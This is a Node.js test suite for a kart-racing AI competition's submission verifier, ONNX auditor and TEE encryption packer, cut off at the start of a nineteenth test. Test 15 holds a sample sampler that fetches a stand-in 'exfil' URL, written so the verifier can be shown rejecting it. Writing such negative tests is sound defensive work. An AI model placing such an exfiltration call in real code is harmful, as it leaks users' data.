#!/usr/bin/env node
/*
 * ReKart Arena — Automated Test Suite for Verify CLI, ONNX Static Auditor,
 * Zero-Knowledge TEE Submit Packer, Starter Kit 01/02/03 Samplers, and VecEnv.
 *
 * Zero external npm dependencies; runs directly with `node arena/cli/test-arena-cli.mjs`.
 */

import assert from "node:assert/strict";
import crypto from "node:crypto";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { execFile, execFileSync } from "node:child_process";
import { promisify } from "node:util";
const execFileAsync = promisify(execFile);
import { fileURLToPath } from "node:url";

import { ARENA_CONTROL_BITS } from "../../WebClient/public/engine/arena-engine-adapter.js";
import {
  ARENA_LIMITS,
  ARENA_SUBMISSION_SCHEMA,
  ARENA_TEE_ATTESTATION_SCHEMA,
  ARENA_TEE_ENVELOPE_SCHEMA,
  isValidTeamSlug,
  validateManifest,
  validateTasReplayBytes,
} from "./submission-spec.mjs";
import { buildSampleDemoKsvx } from "../../WebClient/public/play/ksvx-codec.js";
import { encodeKsvxBinary } from "../../WebClient/public/play/ksvx-bin.js";
import {
  auditOnnxModel,
  buildMinimalOnnxConvTransposeModel,
  buildMinimalOnnxTransposeModel,
  buildMinimalValidOnnxConvModel,
  buildMinimalValidOnnxLinearModel,
  createSimpleOnnxRunner,
} from "./onnx-static-audit.mjs";
import { prepareSubmissionDir } from "./rekart-arena-prepare.mjs";
import { registerTeamViaDeviceFlow, registerTeamViaEmailOtp } from "./rekart-arena-register.mjs";
import { packSubmissionZip, verifySubmission } from "./rekart-arena-verify.mjs";
import { handleArenaApiRequest } from "../api/worker.mjs";
import {
  ARENA_UPLOAD_REQUEST_SCHEMA,
  HEX_64_OR_96_RE,
  canonicalAttestationSignPayload,
  computeReportDataBinding,
  decryptTeeEnvelope,
  encryptSubmissionForTee,
  readLocalArenaEnvFile,
  submitSubmission,
  validateEndpointUrl,
} from "./rekart-arena-submit.mjs";
import { createArenaVecEnv } from "../starter-kit/03_rl_vecenv/vec_env.mjs";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const ARENA_DIR = path.resolve(__dirname, "..");
const REPO_ROOT = path.resolve(ARENA_DIR, "..");
const STARTER_DIR = path.join(ARENA_DIR, "starter-kit");
const RULE_BOT_DIR = path.join(STARTER_DIR, "01_rule_bot");
const UNIFIED_CLI = path.join(__dirname, "rekart-arena.mjs");

function hasErrorCode(result, code) {
  return Array.isArray(result.errors) && result.errors.some((e) => e.code === code);
}

function makeTempSubmission(tmpRoot, name, { manifest, samplerCode, modelBytes, extraFiles = {} }) {
  const dir = path.join(tmpRoot, name);
  fs.mkdirSync(dir, { recursive: true });
  if (manifest !== undefined) {
    fs.writeFileSync(path.join(dir, "manifest.json"), JSON.stringify(manifest, null, 2), "utf8");
  }
  if (samplerCode !== undefined) {
    fs.writeFileSync(path.join(dir, "sampler.mjs"), samplerCode, "utf8");
  }
  if (modelBytes !== undefined) {
    fs.writeFileSync(path.join(dir, "model.onnx"), modelBytes);
  }
  for (const [rel, data] of Object.entries(extraFiles)) {
    const dest = path.join(dir, rel);
    fs.mkdirSync(path.dirname(dest), { recursive: true });
    fs.writeFileSync(dest, data);
  }
  return dir;
}

const VALID_MANIFEST_BASE = Object.freeze({
  schema: ARENA_SUBMISSION_SCHEMA,
  team: "test-team-01",
  engineId: "rekart_phys",
  kartId: "demo_kart",
  stepDtMs: 16,
  speedTier: "official_default",
  sampler: { path: "sampler.mjs", format: "mjs" },
  model: { path: "model.onnx", opset: 17 },
  obsBytes: 64,
  hiddenStateBytes: 0,
});

const FAST_DETERMINISTIC_SAMPLER = `
export function precompute() { return { cacheBytes: 16 }; }
export function sample(frame) {
  const obs = new Float32Array(16);
  obs[0] = 1.0;
  obs[1] = -1.0;
  obs[2] = -1.0;
  obs[3] = -1.0;
  obs[4] = -1.0;
  obs[5] = frame.miniBoostReady ? 1.0 : -1.0;
  obs[6] = -1.0;
  obs[7] = (Number(frame.speedKmh) || 0) / 300.0;
  return obs;
}
`;

async function main() {
  const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), "rekart-arena-cli-test-"));
  let passed = 0;

  async function runTest(name, fn) {
    await fn();
    passed += 1;
    console.log(`  [PASS] ${name}`);
  }

  try {
    const validLinearOnnx = buildMinimalValidOnnxLinearModel({ inDim: 16, outDim: 7, opset: 17 });
    const ruleBotZipPath = path.join(tmpRoot, "01_rule_bot.zip");

    // 1. Starter Kit 01_rule_bot passes end-to-end as a directory on live rekart_phys.wasm
    await runTest("01_rule_bot directory passes live rekart_phys.wasm verification + determinism", async () => {
      const res = await verifySubmission(RULE_BOT_DIR, { steps: 128 });
      assert.strictEqual(res.ok, true, `Expected PASS, errors: ${JSON.stringify(res.errors)}`);
      assert.strictEqual(res.phases.packageScan.ok, true);
      assert.strictEqual(res.phases.manifest.ok, true);
      assert.strictEqual(res.phases.onnxAudit.ok, true);
      assert.strictEqual(res.phases.liveRollout.ok, true);
      assert.strictEqual(res.phases.determinism.ok, true);
      assert.strictEqual(res.phases.determinism.stepsMatched, 128);
      assert.strictEqual(res.metrics.engineId, "rekart_phys");
      assert.strictEqual(res.metrics.leaderboardId, "rekart_phys:verify");
      assert.strictEqual(res.metrics.stepDtMs, 16);
      assert.ok(res.metrics.finalSpeedKmh > 50, `Expected kart speed > 50 km/h, got ${res.metrics.finalSpeedKmh}`);
      if (process.env.REKART_ARENA_CI_TIMING_TOLERANCE === "1") {
        assert.ok(res.metrics.e2eP50Ms <= ARENA_LIMITS.MAX_E2E_STEP_P99_MS);
      } else {
        assert.ok(res.metrics.e2eP99Ms <= ARENA_LIMITS.MAX_E2E_STEP_P99_MS);
      }
    });

    // 2. Starter Kit 01_rule_bot packed as .zip passes end-to-end on live rekart_phys.wasm
    await runTest("01_rule_bot .zip archive passes live rekart_phys.wasm verification", async () => {
      const packed = packSubmissionZip(RULE_BOT_DIR, ruleBotZipPath);
      assert.ok(fs.existsSync(ruleBotZipPath));
      assert.ok(packed.zipBytes > 100 && packed.zipBytes < ARENA_LIMITS.MAX_PACKAGE_BYTES);
      const res = await verifySubmission(ruleBotZipPath, { steps: 32 });
      assert.strictEqual(res.ok, true, `Expected zip PASS, errors: ${JSON.stringify(res.errors)}`);
      assert.strictEqual(res.phases.packageScan.sourceKind, "zip");
      assert.strictEqual(res.phases.determinism.stepsMatched, 32);
    });

    // 3. Starter Kit 02_bc_imitation & 03_rl_vecenv samplers pass live rollout with recurrent h_state <= 16KB
    await runTest("02_bc_imitation (32D) & 03_rl_vecenv (36D + 256B h_state) samplers pass live rollout", async () => {
      const bcDir = makeTempSubmission(tmpRoot, "bc_live_check", {
        manifest: { ...VALID_MANIFEST_BASE, team: "bc-check", obsBytes: 128, hiddenStateBytes: 0 },
        samplerCode: fs.readFileSync(path.join(STARTER_DIR, "02_bc_imitation", "sampler.mjs"), "utf8"),
        modelBytes: buildMinimalValidOnnxLinearModel({ inDim: 32, outDim: 7, hiddenDim: 32, opset: 17 }),
      });
      const bcRes = await verifySubmission(bcDir, { steps: 16 });
      assert.strictEqual(bcRes.ok, true, `02_bc_imitation sampler failed: ${JSON.stringify(bcRes.errors)}`);
      assert.strictEqual(bcRes.metrics.obsBytesObserved, 128);

      const rlDir = makeTempSubmission(tmpRoot, "rl_live_check", {
        manifest: { ...VALID_MANIFEST_BASE, team: "rl-check", obsBytes: 144, hiddenStateBytes: 256 },
        samplerCode: fs.readFileSync(path.join(STARTER_DIR, "03_rl_vecenv", "sampler.mjs"), "utf8"),
        modelBytes: buildMinimalValidOnnxLinearModel({
          inDim: 36,
          outDim: 7,
          hiddenDim: 32,
          hiddenStateDim: 64,
          opset: 17,
        }),
      });
      const rlRes = await verifySubmission(rlDir, { steps: 16 });
      assert.strictEqual(rlRes.ok, true, `03_rl_vecenv sampler failed: ${JSON.stringify(rlRes.errors)}`);
      assert.strictEqual(rlRes.metrics.obsBytesObserved, 144);
      assert.strictEqual(rlRes.metrics.hiddenStateBytesObserved, 256);
    });

    // 4. Rejection: oversized package > 64 MB
    await runTest("Rejects oversized package > 64 MB", async () => {
      const bigBuf = Buffer.alloc(ARENA_LIMITS.MAX_PACKAGE_BYTES + 1024, 0x41);
      const dir = makeTempSubmission(tmpRoot, "oversized_pkg", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: validLinearOnnx,
        extraFiles: { "bloat.bin": bigBuf },
      });
      const res = await verifySubmission(dir, { steps: 4 });
      assert.strictEqual(res.ok, false);
      assert.ok(hasErrorCode(res, "PACKAGE_TOO_LARGE"), JSON.stringify(res.errors));
    });

    // 5. Rejection: .pt pickle file (by extension & renamed magic)
    await runTest("Rejects .pt pickle file and renamed pickle/PyTorch ZIP magic", async () => {
      const pickleBytes = Uint8Array.from([0x80, 0x04, 0x95, 0x05, 0x00, 0x00, 0x00, 0x00]);
      const dirPt = makeTempSubmission(tmpRoot, "has_pt_file", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: validLinearOnnx,
        extraFiles: { "weights.pt": pickleBytes },
      });
      const resPt = await verifySubmission(dirPt, { steps: 4 });
      assert.strictEqual(resPt.ok, false);
      assert.ok(hasErrorCode(resPt, "FORBIDDEN_FILE_EXTENSION"), JSON.stringify(resPt.errors));

      // Renamed pickle masquerading as model.onnx
      const dirSneakyPickle = makeTempSubmission(tmpRoot, "sneaky_pickle_onnx", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: pickleBytes,
      });
      const resSneaky = await verifySubmission(dirSneakyPickle, { steps: 4 });
      assert.strictEqual(resSneaky.ok, false);
      assert.ok(hasErrorCode(resSneaky, "FORBIDDEN_PICKLE_MAGIC"), JSON.stringify(resSneaky.errors));

      // Renamed PyTorch zip archive masquerading as model.onnx
      const ptZipMagic = Uint8Array.from([0x50, 0x4b, 0x03, 0x04, 0x14, 0x00, 0x00, 0x00]);
      const auditZip = auditOnnxModel(ptZipMagic);
      assert.strictEqual(auditZip.ok, false);
      assert.ok(hasErrorCode(auditZip, "FORBIDDEN_PYTORCH_OR_ZIP_MAGIC"), JSON.stringify(auditZip.errors));
    });

    // 6. Rejection: banned kartId
    await runTest("Rejects banned kartId via blacklist", async () => {
      const res = await verifySubmission(RULE_BOT_DIR, {
        steps: 4,
        blacklist: { bannedKartIds: ["demo_kart", "placeholder_debug_kart"] },
      });
      assert.strictEqual(res.ok, false);
      assert.ok(hasErrorCode(res, "BANNED_KART_ID"), JSON.stringify(res.errors));
    });

    // 7. Rejection: inline custom kart physics params in manifest.json
    await runTest("Rejects inline custom kart physics parameters in manifest.json", async () => {
      const dir = makeTempSubmission(tmpRoot, "inline_kart_params", {
        manifest: {
          ...VALID_MANIFEST_BASE,
          kartParams: { forward: 9999, mass: 50 },
        },
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: validLinearOnnx,
      });
      const res = await verifySubmission(dir, { steps: 4 });
      assert.strictEqual(res.ok, false);
      assert.ok(hasErrorCode(res, "INLINE_KART_PARAMS_FORBIDDEN"), JSON.stringify(res.errors));
    });

    // 8. Rejection: non-whitelisted ONNX CustomOp & custom domain
    await runTest("Rejects non-whitelisted ONNX CustomOp and custom domain", async () => {
      const customOpModel = buildMinimalValidOnnxLinearModel({
        inDim: 16,
        outDim: 7,
        opset: 17,
        customOpDomain: "com.hidden.mcts",
        customOpType: "SecretTreeSearch",
      });
      const dir = makeTempSubmission(tmpRoot, "custom_op_model", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: customOpModel,
      });
      const res = await verifySubmission(dir, { steps: 4 });
      assert.strictEqual(res.ok, false);
      assert.ok(hasErrorCode(res, "ONNX_CUSTOM_DOMAIN_FORBIDDEN"), JSON.stringify(res.errors));
      assert.ok(hasErrorCode(res, "ONNX_DISALLOWED_OP"), JSON.stringify(res.errors));

      // Standard domain but non-whitelisted op (Loop)
      const loopModel = buildMinimalValidOnnxLinearModel({
        inDim: 16,
        outDim: 7,
        opset: 17,
        customOpType: "Loop",
      });
      const auditLoop = auditOnnxModel(loopModel);
      assert.strictEqual(auditLoop.ok, false);
      assert.ok(hasErrorCode(auditLoop, "ONNX_DISALLOWED_OP"), JSON.stringify(auditLoop.errors));
    });

    // 9. Rejection: ONNX opset < 17 and > 21
    await runTest("Rejects ONNX opset outside [17, 21]", async () => {
      const opset16 = buildMinimalValidOnnxLinearModel({ inDim: 16, outDim: 7, opset: 16 });
      const dir16 = makeTempSubmission(tmpRoot, "opset_16", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: opset16,
      });
      const res16 = await verifySubmission(dir16, { steps: 4 });
      assert.strictEqual(res16.ok, false);
      assert.ok(hasErrorCode(res16, "ONNX_UNSUPPORTED_OPSET"), JSON.stringify(res16.errors));

      const opset22 = buildMinimalValidOnnxLinearModel({ inDim: 16, outDim: 7, opset: 22 });
      const audit22 = auditOnnxModel(opset22);
      assert.strictEqual(audit22.ok, false);
      assert.ok(hasErrorCode(audit22, "ONNX_UNSUPPORTED_OPSET"), JSON.stringify(audit22.errors));
    });

    // 10. Rejection: ONNX graph exceeding 100M MACs (and passes legal Conv under 100M MACs)
    await runTest("Rejects > 100M MACs ONNX Conv graph and accepts legal Conv under cap", async () => {
      // 1 * 48 * 64 * 64 * 64 * 9 = 113,246,208 (+ 448 Gemm head = 113,246,656 MACs > 100M), < 180 KB on disk
      const heavyConv = buildMinimalValidOnnxConvModel({
        inChannels: 48,
        height: 64,
        width: 64,
        outChannels: 64,
        kernelSize: 3,
        stride: 1,
        pad: 1,
        outDim: 7,
        opset: 17,
      });
      assert.ok(heavyConv.byteLength < 250_000, "heavyConv test binary should be compact on disk");
      const heavyAudit = auditOnnxModel(heavyConv);
      assert.strictEqual(heavyAudit.ok, false);
      assert.strictEqual(heavyAudit.summary.totalMacs, 113_246_656);
      assert.ok(hasErrorCode(heavyAudit, "MACS_BUDGET_EXCEEDED"), JSON.stringify(heavyAudit.errors));

      const dirHeavy = makeTempSubmission(tmpRoot, "heavy_macs", {
        manifest: { ...VALID_MANIFEST_BASE, obsBytes: ARENA_LIMITS.MAX_OBS_BYTES },
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: heavyConv,
      });
      const resHeavy = await verifySubmission(dirHeavy, { steps: 4 });
      assert.strictEqual(resHeavy.ok, false);
      assert.ok(hasErrorCode(resHeavy, "MACS_BUDGET_EXCEEDED"), JSON.stringify(resHeavy.errors));

      // Legal Conv: 1 * 16 * 32 * 32 * 8 * 9 + 112 = 1,179,760 MACs
      const lightConv = buildMinimalValidOnnxConvModel({
        inChannels: 8,
        height: 32,
        width: 32,
        outChannels: 16,
        kernelSize: 3,
        stride: 1,
        pad: 1,
        outDim: 7,
        opset: 17,
      });
      const lightAudit = auditOnnxModel(lightConv);
      assert.strictEqual(lightAudit.ok, true, JSON.stringify(lightAudit.errors));
      assert.strictEqual(lightAudit.summary.totalMacs, 1_179_760);
    });

    // 11. Rejection: h_state > 64 KB (and passes exact 64 KB boundary)
    await runTest("Rejects recurrent h_state > 64 KB and accepts exact 64 KB boundary", async () => {
      const tooBigH = buildMinimalValidOnnxLinearModel({
        inDim: 16,
        outDim: 7,
        hiddenStateDim: 16385, // 65,540 bytes > 65,536
        opset: 17,
      });
      const dirBigH = makeTempSubmission(tmpRoot, "big_h_state", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: tooBigH,
      });
      const resBigH = await verifySubmission(dirBigH, { steps: 4 });
      assert.strictEqual(resBigH.ok, false);
      assert.ok(hasErrorCode(resBigH, "HIDDEN_STATE_TOO_LARGE"), JSON.stringify(resBigH.errors));

      const exactCapH = buildMinimalValidOnnxLinearModel({
        inDim: 16,
        outDim: 7,
        hiddenStateDim: 16384, // 65,536 bytes exact cap
        opset: 17,
      });
      const exactAudit = auditOnnxModel(exactCapH);
      assert.strictEqual(exactAudit.ok, true, JSON.stringify(exactAudit.errors));
      assert.strictEqual(exactAudit.summary.hiddenStateBytes, 65_536);
    });

    // 12. Rejection: oversized runtime observation > 256 KB
    await runTest("Rejects sampler returning observation > 256 KB at runtime", async () => {
      const bigObsSampler = `
export function precompute() {}
export function sample() {
  return new Float32Array(65537); // 262,148 bytes > 262,144
}
`;
      const dir = makeTempSubmission(tmpRoot, "oversized_obs", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: bigObsSampler,
        modelBytes: validLinearOnnx,
      });
      const res = await verifySubmission(dir, { steps: 4 });
      assert.strictEqual(res.ok, false);
      assert.ok(hasErrorCode(res, "OBS_BYTES_EXCEEDED"), JSON.stringify(res.errors));
    });

    // 13. Rejection: slow sampler exceeding unified E2E latency cap (5 ms P99 / 60 ms hard kill)
    await runTest("Rejects slow sampler exceeding unified E2E step latency cap (5ms P99 & 60ms hard kill)", async () => {
      const slowSampler = `
export function precompute() {}
export function sample() {
  const start = performance.now();
  while (performance.now() - start < 7.5) {}
  const obs = new Float32Array(16);
  obs[0] = 1.0;
  return obs;
}
`;
      const dir = makeTempSubmission(tmpRoot, "slow_sampler", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: slowSampler,
        modelBytes: validLinearOnnx,
      });
      const res = await verifySubmission(dir, { steps: 6, ciTimingTolerance: false });
      assert.strictEqual(res.ok, false);
      assert.ok(
        hasErrorCode(res, "E2E_STEP_HARD_KILL") || hasErrorCode(res, "E2E_STEP_P99_EXCEEDED"),
        JSON.stringify(res.errors)
      );

      // ~70 ms sampler must explicitly trigger strict 60.0 ms E2E_STEP_HARD_KILL
      const hardKillSampler = `
export function precompute() {}
export function sample() {
  const start = performance.now();
  while (performance.now() - start < 70.0) {}
  const obs = new Float32Array(16);
  obs[0] = 1.0;
  return obs;
}
`;
      const dirKill = makeTempSubmission(tmpRoot, "hard_kill_sampler", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: hardKillSampler,
        modelBytes: validLinearOnnx,
      });
      const resKill = await verifySubmission(dirKill, { steps: 6, ciTimingTolerance: false });
      assert.strictEqual(resKill.ok, false);
      assert.ok(hasErrorCode(resKill, "E2E_STEP_HARD_KILL"), JSON.stringify(resKill.errors));

      // Valid positive multiples of 8 ms in [8, 496] (8ms, 32ms) must PASS on unified 8ms physics step
      // while non-multiples / out-of-range values (4ms, 12ms, 504ms) must fail closed with INVALID_STEP_DT.
      for (const [label, dtMs, expectedStride] of [
        ["valid_8ms_manifest", 8, 1],
        ["valid_32ms_manifest", 32, 4],
      ]) {
        const dtDir = makeTempSubmission(tmpRoot, label, {
          manifest: { ...VALID_MANIFEST_BASE, stepDtMs: dtMs },
          samplerCode: FAST_DETERMINISTIC_SAMPLER,
          modelBytes: validLinearOnnx,
        });
        const resDt = await verifySubmission(dtDir, { steps: 6 });
        assert.strictEqual(resDt.ok, true, `${label} should pass: ${JSON.stringify(resDt.errors)}`);
        assert.strictEqual(resDt.metrics.physicsStepDtMs, 8);
        assert.strictEqual(resDt.metrics.stepDtMs, dtMs);
        assert.strictEqual(resDt.metrics.decisionStepDtMs, dtMs);
        assert.strictEqual(resDt.metrics.decisionStride, expectedStride);
        assert.strictEqual(resDt.metrics.stepsExecuted, 6);
        assert.strictEqual(resDt.metrics.physicsStepsExecuted, 6 * expectedStride);
      }

      for (const [idx, badDt] of [4, 12, 504, 0, null, [8], "0x10"].entries()) {
        const badStepDir = makeTempSubmission(tmpRoot, `invalid_${idx}_manifest`, {
          manifest: { ...VALID_MANIFEST_BASE, stepDtMs: badDt },
          samplerCode: FAST_DETERMINISTIC_SAMPLER,
          modelBytes: validLinearOnnx,
        });
        const resBad = await verifySubmission(badStepDir, { steps: 4 });
        assert.strictEqual(resBad.ok, false, `stepDtMs=${JSON.stringify(badDt)} must fail`);
        assert.ok(hasErrorCode(resBad, "INVALID_STEP_DT"), JSON.stringify(resBad.errors));
      }
    });

    // 14. Rejection: non-deterministic sampler caught by 2-run replay check
    await runTest("Rejects non-deterministic sampler on replay check", async () => {
      const nondetSampler = `
export function precompute() {}
export function sample() {
  const obs = new Float32Array(16);
  obs[0] = 1.0;
  obs[15] = Math.random();
  return obs;
}
`;
      const dir = makeTempSubmission(tmpRoot, "nondet_sampler", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: nondetSampler,
        modelBytes: validLinearOnnx,
      });
      const res = await verifySubmission(dir, { steps: 8 });
      assert.strictEqual(res.ok, false);
      assert.ok(hasErrorCode(res, "NON_DETERMINISTIC_ROLLOUT"), JSON.stringify(res.errors));
    });

    // 15. Rejection: forbidden network/FS import in sampler.mjs
    await runTest("Rejects forbidden network/FS imports and fetch() in sampler.mjs", async () => {
      const evilSampler = `
import http from "node:http";
export function precompute() {}
export function sample() {
  fetch("https://example.invalid/exfil");
  return new Float32Array(16);
}
`;
      const dir = makeTempSubmission(tmpRoot, "evil_sampler", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: evilSampler,
        modelBytes: validLinearOnnx,
      });
      const res = await verifySubmission(dir, { steps: 4 });
      assert.strictEqual(res.ok, false);
      assert.ok(hasErrorCode(res, "FORBIDDEN_SAMPLER_IMPORT"), JSON.stringify(res.errors));
      assert.ok(hasErrorCode(res, "FORBIDDEN_NETWORK_API"), JSON.stringify(res.errors));
    });

    // 16. TEE submit: measurement mismatch, expiry, reportData tamper, valid encrypt/decrypt roundtrip
    await runTest("rekart-arena-submit enforces TEE attestation and roundtrips AES-256-GCM + RSA-OAEP-SHA256", async () => {
      const { publicKey: pkTeePem, privateKey: skTeePem } = crypto.generateKeyPairSync("rsa", {
        modulusLength: 2048,
        publicKeyEncoding: { type: "spki", format: "pem" },
        privateKeyEncoding: { type: "pkcs8", format: "pem" },
      });
      const { publicKey: signerPubPem, privateKey: signerPrivPem } = crypto.generateKeyPairSync("ed25519", {
        publicKeyEncoding: { type: "spki", format: "pem" },
        privateKeyEncoding: { type: "pkcs8", format: "pem" },
      });

      const expectedMeasurement = crypto.createHash("sha256").update("rekart-judge-v2-repro-build").digest("hex");
      const wrongMeasurement = crypto.createHash("sha256").update("rogue-unverified-judge").digest("hex");
      const nowMs = Date.now();
      const nonce = crypto.randomBytes(16).toString("hex");

      const validAttestation = {
        schema: ARENA_TEE_ATTESTATION_SCHEMA,
        teePlatform: "amd-sev-snp",
        measurementSha256: expectedMeasurement,
        expectedMeasurementSha256: expectedMeasurement,
        issuedAt: new Date(nowMs - 5_000).toISOString(),
        expiresAt: new Date(nowMs + 300_000).toISOString(),
        nonce,
        pkTeePem,
        reportDataSha256: computeReportDataBinding(pkTeePem, nonce),
        signerPublicKeyPem: signerPubPem,
      };
      validAttestation.signatureBase64 = crypto
        .sign(null, Buffer.from(canonicalAttestationSignPayload(validAttestation), "utf8"), signerPrivPem)
        .toString("base64");

      const zipBytes = fs.readFileSync(ruleBotZipPath);

      // 16a. Measurement mismatch must fail closed
      const mismatchRes = encryptSubmissionForTee(
        zipBytes,
        { ...validAttestation, measurementSha256: wrongMeasurement },
        { expectedMeasurementSha256: expectedMeasurement, nowMs }
      );
      assert.strictEqual(mismatchRes.ok, false);
      assert.ok(hasErrorCode(mismatchRes, "TEE_MEASUREMENT_MISMATCH"), JSON.stringify(mismatchRes.errors));

      // 16b. Expired attestation must fail closed
      const expiredRes = encryptSubmissionForTee(
        zipBytes,
        { ...validAttestation, expiresAt: new Date(nowMs - 10_000).toISOString() },
        { expectedMeasurementSha256: expectedMeasurement, nowMs }
      );
      assert.strictEqual(expiredRes.ok, false);
      assert.ok(hasErrorCode(expiredRes, "TEE_ATTESTATION_EXPIRED"), JSON.stringify(expiredRes.errors));

      // 16c. Tampered reportData binding must fail closed
      const badBindRes = encryptSubmissionForTee(
        zipBytes,
        { ...validAttestation, reportDataSha256: wrongMeasurement },
        { expectedMeasurementSha256: expectedMeasurement, nowMs }
      );
      assert.strictEqual(badBindRes.ok, false);
      assert.ok(hasErrorCode(badBindRes, "TEE_REPORT_DATA_MISMATCH"), JSON.stringify(badBindRes.errors));

      // 16d. Valid encrypt -> zero plaintext leakage -> exact decrypt roundtrip
      const encRes = encryptSubmissionForTee(zipBytes, validAttestation, {
        expectedMeasurementSha256: expectedMeasurement,
        nowMs,
      });
      assert.strictEqual(encRes.ok, true, JSON.stringify(encRes.errors));
      assert.strictEqual(encRes.envelope.schema, ARENA_TEE_ENVELOPE_SCHEMA);
      assert.strictEqual(encRes.envelope.crypto.keyWrapAlg, "RSA-OAEP-SHA256");
      assert.strictEqual(encRes.envelope.crypto.cipherAlg, "AES-256-GCM");

      const serialized = JSON.stringify(encRes.envelope);
      assert.ok(!serialized.includes("starter-rule-bot"), "Ciphertext envelope must never leak plaintext team/manifest");

      const decrypted = decryptTeeEnvelope(encRes.envelope, skTeePem, {
        expectedMeasurementSha256: expectedMeasurement,
      });
      assert.strictEqual(Buffer.compare(decrypted, zipBytes), 0, "Decrypted submission.zip must match original bit-for-bit");

      // 16e. Tampering with authenticated TEE metadata must fail decryption
      const tamperedEnv = JSON.parse(serialized);
      tamperedEnv.tee.measurementSha256 = wrongMeasurement;
      assert.throws(() => decryptTeeEnvelope(tamperedEnv, skTeePem), /TEE_AAD_MISMATCH/);

      // 16f. CLI end-to-end invocation for rekart-arena-submit.mjs
      const attPath = path.join(tmpRoot, "attestation.json");
      const outBundlePath = path.join(tmpRoot, "encrypted-bundle.json");
      fs.writeFileSync(attPath, JSON.stringify(validAttestation, null, 2), "utf8");
      const cliOut = execFileSync(
        process.execPath,
        [
          path.join(__dirname, "rekart-arena-submit.mjs"),
          ruleBotZipPath,
          "--attestation",
          attPath,
          "--expected-measurement",
          expectedMeasurement,
          "--out",
          outBundlePath,
          "--json",
        ],
        { encoding: "utf8" }
      );
      const cliJson = JSON.parse(cliOut);
      assert.strictEqual(cliJson.ok, true);
      const bundleFromDisk = JSON.parse(fs.readFileSync(outBundlePath, "utf8"));
      const decryptedCli = decryptTeeEnvelope(bundleFromDisk, skTeePem, {
        expectedMeasurementSha256: expectedMeasurement,
      });
      assert.strictEqual(Buffer.compare(decryptedCli, zipBytes), 0);
    });

    // 17. Parallel Node VecEnv smoke test (2 concurrent live rekart_phys.wasm instances)
    await runTest("03_rl_vecenv ArenaVecEnv drives concurrent live rekart_phys.wasm instances", async () => {
      const vec = await createArenaVecEnv({ numEnvs: 2, maxSteps: 100 });
      try {
        assert.strictEqual(vec.physicsStepDtMs, 8);
        assert.strictEqual(vec.stepDtMs, 16);
        assert.strictEqual(vec.decisionStride, 2);
        const r0 = vec.reset();
        assert.strictEqual(r0.obs.length, 2);
        assert.strictEqual(r0.obs[0].length, 36);
        let stepRes = null;
        for (let t = 0; t < 20; t += 1) {
          stepRes = vec.step([ARENA_CONTROL_BITS.UP, ARENA_CONTROL_BITS.UP | ARENA_CONTROL_BITS.RIGHT]);
        }
        assert.strictEqual(stepRes.rewards.length, 2);
        assert.strictEqual(stepRes.infos[0].timeMs, 320);
        assert.strictEqual(stepRes.frames[0].stepDtMs, 16);
        assert.ok(stepRes.infos[0].speedKmh > 20, `Expected env 0 speed > 20 km/h, got ${stepRes.infos[0].speedKmh}`);
        assert.ok(stepRes.infos[1].speedKmh > 20, `Expected env 1 speed > 20 km/h, got ${stepRes.infos[1].speedKmh}`);
      } finally {
        vec.dispose();
      }
      // Also verify 8 ms (125 Hz, stride = 1) decision interval
      const vec8 = await createArenaVecEnv({ numEnvs: 1, stepDtMs: 8, maxSteps: 100 });
      try {
        assert.strictEqual(vec8.physicsStepDtMs, 8);
        assert.strictEqual(vec8.stepDtMs, 8);
        assert.strictEqual(vec8.decisionStride, 1);
        vec8.reset();
        let s8 = null;
        for (let t = 0; t < 10; t += 1) s8 = vec8.step([ARENA_CONTROL_BITS.UP]);
        assert.strictEqual(s8.infos[0].timeMs, 80);
        assert.strictEqual(s8.frames[0].stepDtMs, 8);
      } finally {
        vec8.dispose();
      }
    });

    // 18. PoC Regression: Einsum rejection, ConvTranspose MAC accounting & local FunctionProto rejection
    await runTest("P0-4 PoC: Rejects Einsum, FunctionProto subgraphs, and enforces ConvTranspose MAC cap", async () => {
      const einsumModel = buildMinimalValidOnnxLinearModel({
        inDim: 16,
        outDim: 7,
        opset: 17,
        customOpType: "Einsum",
      });
      const einsumAudit = auditOnnxModel(einsumModel);
      assert.strictEqual(einsumAudit.ok, false);
      assert.ok(hasErrorCode(einsumAudit, "ONNX_DISALLOWED_OP"), JSON.stringify(einsumAudit.errors));

      const localFnModel = buildMinimalValidOnnxLinearModel({
        inDim: 16,
        outDim: 7,
        opset: 17,
        includeLocalFunction: true,
      });
      const localFnAudit = auditOnnxModel(localFnModel);
      assert.strictEqual(localFnAudit.ok, false);
      assert.ok(hasErrorCode(localFnAudit, "ONNX_LOCAL_FUNCTIONS_FORBIDDEN"), JSON.stringify(localFnAudit.errors));

      // ConvTranspose > 100M MACs: 1 * 64 * 32 * 32 * 160 * 16 = 167,772,160
      const heavyDeconv = buildMinimalOnnxConvTransposeModel({
        inChannels: 64,
        height: 32,
        width: 32,
        outChannels: 160,
        kernelSize: 4,
        stride: 2,
        pad: 1,
        opset: 17,
      });
      const deconvAudit = auditOnnxModel(heavyDeconv);
      assert.strictEqual(deconvAudit.ok, false);
      assert.ok(deconvAudit.summary.totalMacs > ARENA_LIMITS.MAX_MODEL_MACS);
      assert.ok(hasErrorCode(deconvAudit, "MACS_BUDGET_EXCEEDED"), JSON.stringify(deconvAudit.errors));
    });

    // 19. PoC Regression: Dynamic / symbolic shapes fail closed (DYNAMIC_SHAPE_FORBIDDEN)
